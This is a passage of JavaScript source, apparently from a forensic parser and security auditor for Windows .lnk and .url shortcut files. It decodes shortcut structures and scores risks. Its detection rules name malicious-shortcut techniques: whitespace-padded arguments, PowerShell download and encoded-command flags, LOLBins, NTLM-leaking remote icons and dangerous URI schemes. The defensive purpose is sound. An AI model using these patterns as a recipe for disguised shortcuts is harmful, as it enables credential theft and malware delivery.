        while (p + 8 <= length) {
          const extSize = item.u16(p);
          if (extSize < 8 || extSize > length - p) break;
          const ext = item.sub(p, extSize);
          p += extSize;
          const version = ext.u16(2);
          const sig = ext.u32(4);
          if (sig !== 0xbeef0004 || version < 3) {
            section.add('Item extension', hex32(sig), ext.span());
            continue;
          }
          if (extSize >= 16) {
            const cDos = decodeDosDateTime(ext.u16(8), ext.u16(10));
            const aDos = decodeDosDateTime(ext.u16(12), ext.u16(14));
            if (cDos) section.add('Extension created', cDos, ext.span(8, 4));
            if (aDos) section.add('Extension accessed', aDos, ext.span(12, 4));
          }
          if (version >= 7 && extSize >= 28) {
            const mft = formatMftReference(ext.u64(20));
            if (mft) section.add('MFT reference', mft, ext.span(20, 8));
          }
          let offset = version >= 7 ? 36 : 18;
          if (offset + 2 > extSize) continue;
          const hasLocalized = ext.u16(offset) !== 0;
          offset += 2 + (version >= 8 ? 4 : 0) + (version >= 9 ? 4 : 0);
          if (offset >= extSize) continue;
          const valRes = ext.terminated(offset, true);
          if (valRes.value) full = valRes.value;
          if (hasLocalized && valRes.next < extSize) {
            display = ext.terminated(valRes.next, version >= 7).value;
          }
        }

        shortPath = joinPath(shortPath, name);
        longPath = joinPath(longPath, full);
        localized = joinPath(localized, display || full);
        break;
      }
      default:
        section.add('Item type', hex32(type), item.span());
        break;
    }
  }

  requireOk(pos + 2 === list.size);
  section.add('Short name', shortPath, list.span());
  section.add('Long name', longPath, list.span());
  if (localized && localized !== longPath) {
    section.add('Localized name', localized, list.span());
  }
  return joinPath(volume, longPath);
}

function propertyName(formatGuid, id) {
  if (formatGuid.bare === '9f4c2855-9f79-4b39-a8d0-e1d42de1d5f3') {
    const map = {
      2: 'AppUserModel.RelaunchCommand',
      3: 'AppUserModel.RelaunchIconResource',
      4: 'AppUserModel.RelaunchDisplayNameResource',
      5: 'AppUserModel.ID',
      6: 'AppUserModel.IsDestListSeparator',
      9: 'AppUserModel.PreventPinning',
    };
    if (map[id]) return map[id];
  }
  if (formatGuid.bare === 'b725f130-47ef-101a-a5f1-02608c9eebac' && id === 10) {
    return 'ItemNameDisplay';
  }
  return `Property ${id}`;
}

function propertyValue(typed) {
  const type = typed.u16(0);
  const data = typed.sub(4, typed.size - 4);
  switch (type) {
    case 0: return '(empty)';
    case 1: return '(null)';
    case 2: return String(data.i16(0));
    case 3:
    case 22: return String(data.i32(0));
    case 11: return data.u16(0) ? 'True' : 'False';
    case 16: return String(data.i8(0));
    case 17: return String(data.u8(0));
    case 18: return String(data.u16(0));
    case 19:
    case 23: return String(data.u32(0));
    case 20: return data.i64(0).toString();
    case 21: return data.u64(0).toString();
    case 8:
    case 30:
    case 31: {
      let length = data.u32(0);
      if (type === 31) length *= 2;
      requireOk(length <= 1024 * 1024, 'Excessively long property string.');
      let value = data.sub(4, length).text(type !== 30).replace(/\0+$/, '');
      return value || '(empty string)';
    }
    case 0x101f: {
      const count = data.u32(0);
      requireOk(count <= 4096 && data.size <= 1024 * 1024, 'Property list too large.');
      const items = [];
      let offset = 4;
      for (let i = 0; i < count; i++) {
        const bytesLen = data.u32(offset) * 2;
        offset += 4;
        items.push(data.sub(offset, bytesLen).text(true).replace(/\0+$/, ''));
        offset += (bytesLen + 3) & ~3;
      }
      return items.length ? items.join(', ') : '(empty list)';
    }
    case 64:
      return filetimeToIsoUtc(data.u64(0));
    case 72:
      return data.guid(0).formatted;
    default: {
      const preview = Array.from(data.bytes.subarray(0, Math.min(32, data.size)), (b) =>
        b.toString(16).padStart(2, '0')
      ).join(' ');
      return `VT ${hex16(type)} · ${data.size} bytes · ${preview}`;
    }
  }
}

function readProperties(store, section) {
  let pos = 0;
  while (pos + 4 <= store.size) {
    const size = store.u32(pos);
    if (size === 0) break;
    const storage = store.sub(pos, size);
    pos += size;
    requireOk(storage.u32(4) === 0x53505331, 'Invalid property storage version.');
    const format = storage.guid(8);
    const named = format.bare === 'd5cdd505-2e9c-101b-9397-08002b2cf9ae';
    requireOk(section.fields.length < 4096, 'Too many stored properties.');
    section.add('Property format', format.formatted, storage.span(8, 16));
    let offset = 24;
    while (offset + 4 <= storage.size) {
      const length = storage.u32(offset);
      if (length === 0) break;
      requireOk(section.fields.length < 4096, 'Too many stored properties.');
      const entry = storage.sub(offset, length);
      offset += length;
      const id = entry.u32(4);
      let start = 9;
      let name;
      if (named) {
        requireOk(id >= 2 && id <= 65536 && id % 2 === 0, 'Invalid property name length.');
        name = entry.sub(start, id).terminated(0, true).value;
        start += id;
      } else {
        name = propertyName(format, id);
      }
      section.add(name, propertyValue(entry.sub(start, entry.size - start)), entry.span());
    }
  }
}

function readExtraBlock(b, section, report) {
  const id = b.u32(4);
  section.add('Block', `${hex32(id)}  (${b.size} bytes)`, b.span());

  switch (id) {
    case 0xa0000001:
    case 0xa0000006:
    case 0xa0000007: {
      let res = { value: '', span: b.span() };
      if (b.size >= 788) {
        res = b.sub(268, 520).terminated(0, true);
        if (!res.value) res = b.sub(8, 260).terminated(0, false);
      } else if (b.size >= 268) {
        res = b.sub(8, 260).terminated(0, false);
      }
      if (id === 0xa0000001) {
        section.add('Environment target', res.value, res.span);
        report.sources.envTarget = res.value;
        if (!report.link.target || (report.flags & 0x02000000)) {
          report.link.target = res.value;
        }
      } else if (id === 0xa0000007) {
        section.add('Environment icon', res.value, res.span);
        report.sources.envIcon = res.value;
        if (!report.link.icon) report.link.icon = res.value;
      } else {
        section.add('Darwin ID', res.value, res.span);
      }
      break;
    }
    case 0xa0000002: {
      if (b.size >= 108) {
        section.add('Console colors', consoleColorsSummary(b.u16(8)), b.span(8, 2));
        section.add('Console buffer', `${b.i16(12)} × ${b.i16(14)}`, b.span(12, 4));
        section.add('Console window', `${b.i16(16)} × ${b.i16(18)}`, b.span(16, 4));
        const font = b.sub(44, 64).text(true).split('\0')[0];
        section.add('Console font', font, b.span(44, 64));
      }
      break;
    }
    case 0xa0000003: {
      if (b.size >= 96) {
        const machineId = b.sub(16, 16).text(false).split('\0')[0];
        const g0 = b.guid(32);
        const g1 = b.guid(48);
        const g2 = b.guid(64);
        const g3 = b.guid(80);
        const v1 = decodeUuidV1(g1);
        const bv1 = decodeUuidV1(g3);

        report.tracker = {
          valid: true,
          machineId,
          droidVolume: g0.formatted,
          droidObject: g1.formatted,
          birthVolume: g2.formatted,
          birthObject: g3.formatted,
          macAddress: v1.isV1 ? v1.macAddress : '',
          birthMacAddress: bv1.isV1 ? bv1.macAddress : '',
          multicastOrLocal: v1.multicastOrLocal,
          createdUtc: v1.isV1 ? v1.timestampUtc : '',
          birthCreatedUtc: bv1.isV1 ? bv1.timestampUtc : '',
          clockSequence: v1.isV1 ? v1.clockSequence : -1,
        };

        section.add('Machine ID', machineId, b.span(16, 16));
        section.add('Droid volume', g0.formatted, b.span(32, 16));
        section.add('Droid object', g1.formatted, b.span(48, 16));
        section.add('Birth droid volume', g2.formatted, b.span(64, 16));
        section.add('Birth droid object', g3.formatted, b.span(80, 16));
        if (v1.isV1) {
          section.add('Tracker MAC (UUIDv1)', v1.macAddress + (v1.multicastOrLocal ? ' (local/random)' : ''), b.span(48, 16));
          section.add('Tracker timestamp (UTC)', v1.timestampUtc, b.span(48, 16));
          section.add('Tracker clock sequence', String(v1.clockSequence), b.span(48, 16));
        }
        if (bv1.isV1) {
          if (bv1.macAddress !== v1.macAddress) {
            section.add('Birth MAC (UUIDv1)', bv1.macAddress, b.span(80, 16));
          }
          if (bv1.timestampUtc !== v1.timestampUtc) {
            section.add('Birth timestamp (UTC)', bv1.timestampUtc, b.span(80, 16));
          }
        }
      }
      break;
    }
    case 0xa0000004:
      section.add('Console code page', String(b.u32(8)), b.span(8, 4));
      break;
    case 0xa0000005: {
      const csidl = b.u32(8);
      section.add('Special folder', CSIDL_NAMES.get(csidl) || hex32(csidl), b.span(8, 4));
      break;
    }
    case 0xa0000008: {
      const shim = b.terminated(8, true);
      section.add('Compatibility layer', shim.value, shim.span);
      break;
    }
    case 0xa0000009:
      readProperties(b.sub(8, b.size - 8), section);
      break;
    case 0xa000000b:
      section.add('Known folder', folderName(b.guid(8)), b.span(8, 16));
      break;
    case 0xa000000c:
      section.add('Vista ID list', readItems(b.sub(8, b.size - 8), section), b.span(8, b.size - 8));
      break;
  }
}

// --- Static Security Audit Engine ---
function baseNameLower(path) {
  const s = String(path || '').trim();
  const idx = Math.max(s.lastIndexOf('\\'), s.lastIndexOf('/'));
  return (idx >= 0 ? s.slice(idx + 1) : s).toLowerCase();
}

function extLower(path) {
  const base = baseNameLower(path);
  const dot = base.lastIndexOf('.');
  return dot >= 0 ? base.slice(dot) : '';
}

export function auditReport(report, fileName = '') {
  const findings = [];
  let score = 0;
  let level = 0;

  const add = (severity, ruleId, title, detail, pts) => {
    findings.push({
      severity,
      severityName: RISK_LEVEL_NAMES[severity],
      ruleId,
      title,
      detail,
    });
    score = Math.min(100, score + pts);
    if (severity > level) level = severity;
  };

  const link = report.link;
  const targetLower = (link.target || '').toLowerCase();
  const args = link.arguments || '';
  const argsLower = args.toLowerCase();
  const iconLower = (link.icon || '').toLowerCase();
  const base = baseNameLower(link.target);

  // 1. CVE-2025-9491 (ZDI-CAN-25373) whitespace / control-char argument padding
  if (args.length > 0) {
    let maxRun = 0, curRun = 0, wsCount = 0, ctrlCount = 0, leadingWs = 0;
    let inLeading = true;
    for (let i = 0; i < args.length; i++) {
      const c = args.charCodeAt(i);
      if (c === 0x20 || c === 0x09 || c === 0x0a || c === 0x0d) {
        wsCount++;
        curRun++;
        if (curRun > maxRun) maxRun = curRun;
        if (inLeading) leadingWs++;
        if (c === 0x09 || c === 0x0a || c === 0x0d) ctrlCount++;
      } else {
        curRun = 0;
        inLeading = false;
      }
    }
    if (maxRun >= 30 || leadingWs >= 25 || (ctrlCount >= 3 && wsCount >= 20) || (args.length > 260 && maxRun >= 15)) {
      add(
        4,
        'CVE-2025-9491',
        'Argument whitespace/control-char padding (CVE-2025-9491)',
        `Arguments contain ${wsCount} whitespace chars (longest run: ${maxRun}, control chars: ${ctrlCount}, total length: ${args.length}), hiding payloads past the Windows Properties dialog cutoff.`,
        50
      );
    } else if (maxRun >= 15 || ctrlCount >= 2) {
      add(
        3,
        'CVE-2025-9491',
        'Suspicious whitespace or control characters in arguments',
        `Longest whitespace run is ${maxRun} with ${ctrlCount} control chars.`,
        30
      );
    }
  }

  // 2. LOLBin execution
  const isLolbin = LOLBINS.has(base) || targetLower.includes('%comspec%');
  if (isLolbin) {
    const riskyFlag =
      /(-enc\b|-encodedcommand|-w\s+hidden|-windowstyle\s+hidden|bypass|iex\b|invoke-expression|downloadstring|downloadfile|frombase64string|https?:\/\/|javascript:|vbscript:|\/[ck]\s|-urlcache|scrobj\.dll)/i.test(args);
    add(
      riskyFlag ? 3 : 2,
      'LOLBIN_EXEC',
      `Living-off-the-Land binary target (${base || '%comspec%'})`,
      riskyFlag
        ? 'Target invokes a system interpreter/LOLBin with suspicious execution or download flags.'
        : 'Target points to a system interpreter/LOLBin frequently abused in malicious shortcuts.',
      riskyFlag ? 30 : 15
    );
  }

  // 3. Base64 / Obfuscated arguments
  if (args.length > 0) {
    const carets = (args.match(/\^/g) || []).length;
    const backticks = (args.match(/`/g) || []).length;
    const hasEnc = /(-enc\b|-encodedcommand|frombase64string)/i.test(args);
    const hasLongB64 = /[A-Za-z0-9+/=]{44,}/.test(args);
    const hasEnvSlice = /%[A-Za-z0-9_]+:~-?\d+,\d+%/.test(args);
    if (hasEnc || (hasLongB64 && isLolbin) || carets >= 4 || backticks >= 4 || hasEnvSlice) {
      add(
        3,
        'OBFUSCATED_ARGS',
        'Encoded or obfuscated command arguments',
        `Detected Base64/encoded command flags or shell obfuscation (carets=${carets}, backticks=${backticks}).`,
        25
      );
    }
  }

  // 4. Hidden / Minimized window with LOLBin
  if (link.show === 7 && isLolbin) {
    add(
      2,
      'HIDDEN_WINDOW',
      'Minimized window with script/LOLBin target',
      `ShowCommand is Minimized (7) while invoking ${base}.`,
      15
    );
  }

  // 5. NTLM icon leak (UNC / HTTP icon or workingDir)
  const envIconLower = (report.sources?.envIcon || '').toLowerCase();
  const remoteIcon =
    iconLower.startsWith('\\\\') ||
    iconLower.startsWith('http://') ||
    iconLower.startsWith('https://') ||
    envIconLower.startsWith('\\\\');
  if (remoteIcon) {
    add(
      3,
      'NTLM_ICON_LEAK',
      'Remote UNC/HTTP icon location (NTLM credential leak)',
      `Simply viewing this shortcut in Explorer triggers outbound SMB/WebDAV auth to: ${link.icon || report.sources.envIcon}`,
      30
    );
  }

  // 6. Remote UNC target or URL in arguments
  const uncTarget = targetLower.startsWith('\\\\');
  const urlInArgs = /(https?|ftp):\/\/\S+/i.test(args);
  if (uncTarget || urlInArgs) {
    add(
      3,
      'REMOTE_PAYLOAD',
      uncTarget ? 'Remote UNC network target' : 'Remote URL referenced in arguments',
      uncTarget
        ? `Shortcut executes from remote SMB/UNC share: ${link.target}`
        : 'Command arguments reference a remote network URL.',
      25
    );
  }

  // 7. Icon masquerade or double-extension filename
  const targetExt = extLower(link.target);
  const execTarget =
    isLolbin ||
    ['.exe', '.bat', '.cmd', '.ps1', '.vbs', '.js', '.hta', '.scr', '.msi', '.com', '.pif'].includes(targetExt);
  const masqueradeIcon =
    execTarget &&
    iconLower.length > 0 &&
    /(shell32\.dll|imageres\.dll|pdf|word|excel|powerpnt|acrobat)/i.test(iconLower);
  let doubleExt = false;
  if (fileName && execTarget) {
    const fn = baseNameLower(fileName);
    if (fn.endsWith('.lnk')) {
      const innerExt = extLower(fn.slice(0, -4));
      if (['.pdf', '.doc', '.docx', '.xls', '.xlsx', '.ppt', '.pptx', '.txt', '.jpg', '.png', '.zip'].includes(innerExt)) {
        doubleExt = true;
      }
    }
  }
  if (masqueradeIcon || doubleExt) {
    add(
      3,
      'ICON_MASQUERADE',
      doubleExt
        ? 'Double-extension filename masking executable target'
        : 'Executable/LOLBin target disguised with benign document/system icon',
      doubleExt
        ? `Filename "${fileName}" mimics a document while executing ${base}.`
        : `Executable target (${base}) displays benign icon (${link.icon}).`,
      25
    );
  }

  // 8. Target source mismatch
  const sources = [];
  if (report.sources?.linkInfo) sources.push(['LinkInfo', report.sources.linkInfo]);
  if (report.sources?.idList) sources.push(['IDList', report.sources.idList]);
  if (report.sources?.envTarget) sources.push(['EnvTarget', report.sources.envTarget]);
  if (sources.length >= 2) {
    const firstBase = baseNameLower(sources[0][1]);
    for (let i = 1; i < sources.length; i++) {
      const otherBase = baseNameLower(sources[i][1]);
      if (firstBase && otherBase && firstBase !== otherBase) {
        add(
          3,
          'TARGET_MISMATCH',
          'Conflicting target paths across shortcut structures',
          `${sources[0][0]} points to "${sources[0][1]}" whereas ${sources[i][0]} points to "${sources[i][1]}".`,
          25
        );
        break;
      }
    }
  }

  // 9. Trailing overlay payload
  if (report.trailingSize > 0) {
    const magic = report.overlayMagic || '';
    const dangerousMagic = /(PE Executable|ZIP|Script|Nested Shell Link|CAB|MSI)/i.test(magic);
    add(
      dangerousMagic ? 4 : 2,
      'TRAILING_OVERLAY',
      `Trailing overlay data appended (${report.trailingSize} bytes)`,
      `Detected ${report.trailingSize} bytes after terminal block at offset ${report.trailingOffset} · Magic: ${magic}.`,
      dangerousMagic ? 40 : 20
    );
  }

  // 10. UAC elevation
  if (link.runAsAdmin) {
    add(
      1,
      'RUN_AS_ADMIN',
      'Shortcut requests administrator elevation (RunAsUser)',
      'LinkFlags bit 0x2000 (RunAsUser) is enabled.',
      10
    );
  }

  // 11. Deep relative path traversal
  const rel = report.sources?.relativePath || '';
  const parentHops = (rel.match(/\.\.[/\\]/g) || []).length;
  if (parentHops >= 3) {
    add(
      2,
      'RELATIVE_TRAVERSAL',
      `Deep relative path traversal (${parentHops} levels)`,
      `Relative path traverses ${parentHops} parent directories: ${rel}`,
      15
    );
  }

  let fromScore = 0;
  if (score >= 70) fromScore = 4;
  else if (score >= 45) fromScore = 3;
  else if (score >= 20) fromScore = 2;
  else if (score > 0) fromScore = 1;
  if (fromScore > level) level = fromScore;

  return {
    level,
    levelName: RISK_LEVEL_NAMES[level],
    score,
    findings,
  };
}

// --- Primary .lnk Parser ---
export function parseLnk(inputBytes, options = {}) {
  const data = toUint8Array(inputBytes);
  const encoding = normalizeEncoding(options.encoding ?? options.codePage ?? 'windows-1252');
  const maxMiB = options.maxMiB ?? 16;
  const fileName = options.fileName || '';

  // Optional WASM acceleration path when WASM is loaded and encoding is natively supported by C++ core
  if (
    wasmModule &&
    options.useWasm !== false &&
    ['windows-1252', 'utf-8', 'iso-8859-1', 'windows-1251'].includes(encoding)
  ) {
    try {
      const cp = ENCODING_TO_CODEPAGE[encoding] || 1252;
      const jsonStr = wasmModule.parseLnkJsonWithName
        ? wasmModule.parseLnkJsonWithName(data, cp, fileName)
        : wasmModule.parseLnkJson(data, cp);
      const parsed = JSON.parse(jsonStr);
      parsed.format = 'lnk';
      parsed.engine = 'wasm';
      parsed.encoding = encoding;
      parsed.legacyCandidates = [];
      parsed.hasLegacyNonAscii = false;
      return parsed;
    } catch {
      // Fallback to pure JS parser on any error
    }
  }

  requireOk(
    maxMiB > 0 && maxMiB <= 256 && data.length <= maxMiB * 1024 * 1024,
    'Shortcut exceeds the selected size limit.'
  );
  requireOk(
    data.length >= 76 && LNK_SIGNATURE.every((b, i) => data[i] === b),
    'Invalid Shell Link header or class ID.'
  );

  const ansiSamples = [];
  const file = new Block(data, encoding, 0, ansiSamples);

  const flags = file.u32(20);
  const attributes = file.u32(24);
  const createdUtc = filetimeToIsoUtc(file.u64(28));
  const accessedUtc = filetimeToIsoUtc(file.u64(36));
  const modifiedUtc = filetimeToIsoUtc(file.u64(44));
  const targetSize = file.u32(52);
  const iconIndex = file.i32(56);
  const show = file.u32(60);
  const hotKey = file.u16(64);

  const link = {
    target: '',
    description: '',
    workingDir: '',
    arguments: '',
    icon: '',
    iconIndex,
    show,
    hotKey,
    hotKeyText: formatHotKey(hotKey),
    directory: (attributes & 16) !== 0,
    runAsAdmin: (flags & 0x00002000) !== 0,
  };

  const report = {
    format: 'lnk',
    engine: 'js',
    encoding,
    link,
    effectiveCommand: '',
    flags,
    attributes,
    targetSize,
    createdUtc,
    accessedUtc,
    modifiedUtc,
    fileSha256: sha256Hex(data),
    fileSize: data.length,
    trailingOffset: -1,
    trailingSize: 0,
    overlayMagic: '',
    overlaySha256: '',
    sources: {
      linkInfo: '',
      idList: '',
      relativePath: '',
      envTarget: '',
      envIcon: '',
    },
    tracker: {
      valid: false,
      machineId: '',
      droidVolume: '',
      droidObject: '',
      birthVolume: '',
      birthObject: '',
      macAddress: '',
      birthMacAddress: '',
      multicastOrLocal: false,
      createdUtc: '',
      birthCreatedUtc: '',
      clockSequence: -1,
    },
    legacyCandidates: [],
    hasLegacyNonAscii: false,
    audit: null,
    sections: [],
  };

  const header = makeSection('Header', 'header', { offset: 0, length: 76 });
  header.add('Header signature & CLSID', '0x0000004C · {00021401-0000-0000-C000-000000000046}', { offset: 0, length: 20 });
  header.add('Link flags', formatBits(flags, LINK_FLAG_NAMES), { offset: 20, length: 4 });
  header.add('File attributes', formatBits(attributes, FILE_ATTR_NAMES), { offset: 24, length: 4 });
  header.add('Created', createdUtc, { offset: 28, length: 8 });
  header.add('Accessed', accessedUtc, { offset: 36, length: 8 });
  header.add('Modified', modifiedUtc, { offset: 44, length: 8 });
  header.add('Target size', `${targetSize} bytes`, { offset: 52, length: 4 });
  header.add('Icon index', String(iconIndex), { offset: 56, length: 4 });
  header.add('Window', show === 3 ? 'Maximized' : show === 7 ? 'Minimized' : 'Normal', { offset: 60, length: 4 });
  header.add('Hotkey', link.hotKeyText, { offset: 64, length: 2 });
  report.sections.push(header);

  let pos = 76;
  let idPath = '';
  if (flags & 1) {
    const length = file.u16(pos);
    const itemsSec = makeSection('Target ID list', 'idlist', { offset: pos, length: 2 + length });
    idPath = readItems(file.sub(pos + 2, length), itemsSec);
    report.sources.idList = idPath;
    pos += 2 + length;
    report.sections.push(itemsSec);
  }

  if (flags & 2) {
    const infoSize = file.u32(pos);
    const infoBlk = file.sub(pos, infoSize);
    const infoSec = makeSection('Link information', 'linkinfo', infoBlk.span());
    link.target = readLinkInfo(infoBlk, infoSec);
    report.sources.linkInfo = link.target;
    report.sections.push(infoSec);
    pos += infoSize;
  }

  const stringsSec = makeSection('Strings', 'strings', null);
  const strStart = pos;
  const wide = (flags & 128) !== 0;
  let relative = '';
  const strMeta = [
    [4, 'Description', (v) => { link.description = v; }],
    [8, 'Relative path', (v) => { relative = v; }],
    [16, 'Working directory', (v) => { link.workingDir = v; }],
    [32, 'Arguments', (v) => { link.arguments = v; }],
    [64, 'Icon location', (v) => { link.icon = v; }],
  ];
  for (const [bit, label, setter] of strMeta) {
    if (flags & bit) {
      const count = file.u16(pos) * (wide ? 2 : 1);
      const span = { offset: pos, length: 2 + count };
      const value = file.sub(pos + 2, count).text(wide);
      setter(value);
      stringsSec.add(label, value, span);
      pos += 2 + count;
    }
  }
  if (pos > strStart) stringsSec.span = { offset: strStart, length: pos - strStart };
  report.sources.relativePath = relative;
  if (!link.target) link.target = idPath || relative;
  if (stringsSec.fields.length > 0) report.sections.push(stringsSec);

  const extraSec = makeSection('Extra data', 'extradata', null);
  const extraStart = pos;
  while (pos + 4 <= file.size) {
    const blockSize = file.u32(pos);
    if (blockSize < 4) break;
    requireOk(blockSize >= 8 && extraSec.fields.length < 4096, 'Invalid or excessive extra data.');
    readExtraBlock(file.sub(pos, blockSize), extraSec, report);
    pos += blockSize;
  }
  if (pos > extraStart) extraSec.span = { offset: extraStart, length: pos - extraStart };
  if (extraSec.fields.length > 0) report.sections.push(extraSec);

  if (pos + 4 < file.size) {
    const trailStart = pos + 4;
    const overlayBytes = data.subarray(trailStart);
    report.trailingOffset = trailStart;
    report.trailingSize = overlayBytes.length;
    report.overlayMagic = detectOverlayMagic(overlayBytes);
    report.overlaySha256 = sha256Hex(overlayBytes);

    const overlaySpan = { offset: trailStart, length: overlayBytes.length };
    const overlaySec = makeSection('Trailing overlay', 'overlay', overlaySpan);
    overlaySec.add('Overlay offset', `${trailStart} (${hex32(trailStart)})`, overlaySpan);
    overlaySec.add('Overlay size', `${overlayBytes.length} bytes`, overlaySpan);
    overlaySec.add('Detected magic', report.overlayMagic, {
      offset: trailStart,
      length: Math.min(overlayBytes.length, 64),
    });
    overlaySec.add('Overlay SHA-256', report.overlaySha256, overlaySpan);
    report.sections.push(overlaySec);
  }

  report.hasLegacyNonAscii = ansiSamples.length > 0;
  if (report.hasLegacyNonAscii) {
    report.legacyCandidates = detectLegacyEncodings(ansiSamples);
  }
  report.effectiveCommand = effectiveCommand(link);
  report.audit = auditReport(report, fileName);
  return report;
}

// --- .url Internet Shortcut Parser & Generator ---
export function isUrlBytes(inputBytes, fileName = '') {
  const bytes = toUint8Array(inputBytes);
  if (bytes.length >= 20 && LNK_SIGNATURE.every((b, i) => bytes[i] === b)) return false;
  if (fileName && fileName.toLowerCase().endsWith('.url')) return true;
  const head = new TextDecoder('utf-8', { fatal: false })
    .decode(bytes.subarray(0, Math.min(256, bytes.length)))
    .replace(/^\uFEFF/, '');
  return /\[InternetShortcut\]/i.test(head);
}

function decodeUrlModifiedHex(hexStr) {
  const clean = hexStr.trim();
  if (!/^[0-9a-fA-F]{16,18}$/.test(clean)) return '';
  try {
    let ft = 0n;
    for (let i = 0; i < 8; i++) {
      const byteVal = BigInt(parseInt(clean.slice(i * 2, i * 2 + 2), 16));
      ft |= byteVal << BigInt(i * 8);
    }
    return filetimeToIsoUtc(ft);
  } catch {
    return '';
  }
}

export function auditUrl(urlData, fileName = '') {
  const findings = [];
  let score = 0;
  let level = 0;
  const add = (sev, ruleId, title, detail, pts) => {
    findings.push({ severity: sev, severityName: RISK_LEVEL_NAMES[sev], ruleId, title, detail });
    score = Math.min(100, score + pts);
    if (sev > level) level = sev;
  };

  const url = (urlData.url || '').trim();
  const urlLower = url.toLowerCase();
  const iconLower = (urlData.iconFile || '').trim().toLowerCase();

  if (/^(javascript:|vbscript:|ms-msdt:|search-ms:|mhtml:|shell:|res:)/i.test(urlLower)) {
    add(4, 'URL_DANGEROUS_SCHEME', 'Dangerous URI protocol handler', `URL uses potentially exploitable scheme: ${url}`, 55);
  }
  if (urlLower.startsWith('file://') || urlLower.startsWith('\\\\') || /^[a-z]:\\/i.test(url)) {
    add(3, 'URL_LOCAL_FILE', 'Internet shortcut points to local/UNC path', `URL target references local or SMB path: ${url}`, 35);
  }
  if (iconLower.startsWith('\\\\') || iconLower.startsWith('http://') || iconLower.startsWith('https://')) {
    add(3, 'NTLM_ICON_LEAK', 'Remote IconFile in .url shortcut (NTLM leak risk)', `Viewing this .url in Explorer fetches icon from: ${urlData.iconFile}`, 30);
  }
  if (/\.(exe|msi|bat|cmd|ps1|vbs|hta|scr|iso|lnk|dll)(\?.*)?$/i.test(urlLower)) {
    add(3, 'URL_EXEC_DOWNLOAD', 'URL points directly to executable or script payload', `Target URL ends with an executable/script extension: ${url}`, 30);
  }
  if (fileName && /\.(pdf|docx?|xlsx?|pptx?|jpg|png)\.url$/i.test(fileName)) {
    add(2, 'ICON_MASQUERADE', 'Double-extension .url filename', `Filename "${fileName}" mimics a document.`, 20);
  }

  let fromScore = 0;
  if (score >= 70) fromScore = 4;
  else if (score >= 45) fromScore = 3;
  else if (score >= 20) fromScore = 2;
  else if (score > 0) fromScore = 1;
  if (fromScore > level) level = fromScore;

  return { level, levelName: RISK_LEVEL_NAMES[level], score, findings };
}

export function parseUrl(inputBytes, options = {}) {
  const bytes = toUint8Array(inputBytes);
  const fileName = options.fileName || '';
  let text = '';
  let isUtf16 = false;
  let bomOffset = 0;
  if (bytes.length >= 2 && bytes[0] === 0xff && bytes[1] === 0xfe) {
    text = new TextDecoder('utf-16le').decode(bytes.subarray(2));
    isUtf16 = true;
  } else {
    if (bytes.length >= 3 && bytes[0] === 0xef && bytes[1] === 0xbb && bytes[2] === 0xbf) {
      bomOffset = 3;
    }
    text = new TextDecoder('utf-8', { fatal: false }).decode(bytes.subarray(bomOffset));
  }

  const lines = text.split(/\r?\n/);
  const urlObj = {
    url: '',
    iconFile: '',
    iconIndex: 0,
    workingDir: '',
    hotKey: 0,
    modified: '',
    extraFields: {},
  };

  const mainSec = makeSection('Internet Shortcut (.url)', 'header', { offset: 0, length: bytes.length });
  const extraSec = makeSection('Additional INI Fields', 'extradata', null);

  let currentSection = '';
  let searchPos = bomOffset;
  const asciiBytes = isUtf16 ? null : bytes;

  for (const rawLine of lines) {
    const line = rawLine.trim();
    const lineByteLen = new TextEncoder().encode(rawLine).length;
    let lineSpan = { offset: Math.min(searchPos, Math.max(0, bytes.length - 1)), length: Math.max(1, Math.min(lineByteLen, bytes.length - searchPos)) };
    if (asciiBytes) {
      // Advance cursor faithfully in UTF-8 bytes (including blank lines)
      searchPos = Math.min(bytes.length, searchPos + lineByteLen);
      if (searchPos < bytes.length && bytes[searchPos] === 0x0d) searchPos++;
      if (searchPos < bytes.length && bytes[searchPos] === 0x0a) searchPos++;
    } else if (isUtf16) {
      lineSpan = { offset: 0, length: bytes.length };
    }

    if (!line || line.startsWith(';') || line.startsWith('#')) continue;
    if (line.startsWith('[') && line.endsWith(']')) {
      currentSection = line.slice(1, -1).trim();
      continue;
    }
    const eq = line.indexOf('=');
    if (eq < 0) continue;
    const key = line.slice(0, eq).trim();
    const val = line.slice(eq + 1).trim();
    const keyLower = key.toLowerCase();

    if (currentSection.toLowerCase() === 'internetshortcut' || currentSection === '') {
      if (keyLower === 'url') {
        urlObj.url = val;
        mainSec.add('URL', val, lineSpan);
      } else if (keyLower === 'iconfile') {
        urlObj.iconFile = val;
        mainSec.add('IconFile', val, lineSpan);
      } else if (keyLower === 'iconindex') {
        urlObj.iconIndex = parseInt(val, 10) || 0;
        mainSec.add('IconIndex', val, lineSpan);
      } else if (keyLower === 'workingdirectory') {
        urlObj.workingDir = val;
        mainSec.add('WorkingDirectory', val, lineSpan);
      } else if (keyLower === 'hotkey') {
        urlObj.hotKey = parseInt(val, 10) || 0;
        mainSec.add('HotKey', `${val} (${formatHotKey(urlObj.hotKey)})`, lineSpan);
      } else if (keyLower === 'modified') {
        urlObj.modified = val;
        const iso = decodeUrlModifiedHex(val);
        mainSec.add('Modified', iso ? `${iso} (raw: ${val})` : val, lineSpan);
      } else {
        urlObj.extraFields[key] = val;
        extraSec.add(key, val, lineSpan);
      }
    } else {
      urlObj.extraFields[`[${currentSection}] ${key}`] = val;
      extraSec.add(`[${currentSection}] ${key}`, val, lineSpan);
    }
  }

  requireOk(
    Boolean(urlObj.url) || mainSec.fields.length > 0 || extraSec.fields.length > 0,
    'Invalid or empty .url Internet Shortcut file.'
  );

  const sections = [mainSec];
  if (extraSec.fields.length > 0) sections.push(extraSec);

  const link = {
    target: urlObj.url,
    description: '',
    workingDir: urlObj.workingDir,
    arguments: '',
    icon: urlObj.iconFile,
    iconIndex: urlObj.iconIndex,
    show: 1,
    hotKey: urlObj.hotKey,
    hotKeyText: formatHotKey(urlObj.hotKey),
    directory: false,
    runAsAdmin: false,
  };

  return {
    format: 'url',
    engine: 'js',
    encoding: isUtf16 ? 'utf-16le' : 'utf-8',
    link,
    urlShortcut: urlObj,
    effectiveCommand: urlObj.url,
    flags: 0,
    attributes: 0,
    targetSize: 0,
    createdUtc: 'Unknown',
    accessedUtc: 'Unknown',
    modifiedUtc: decodeUrlModifiedHex(urlObj.modified) || 'Unknown',
    fileSha256: sha256Hex(bytes),
    fileSize: bytes.length,
    trailingOffset: -1,
    trailingSize: 0,
    overlayMagic: '',
    overlaySha256: '',
    sources: { linkInfo: '', idList: '', relativePath: '', envTarget: '', envIcon: '' },
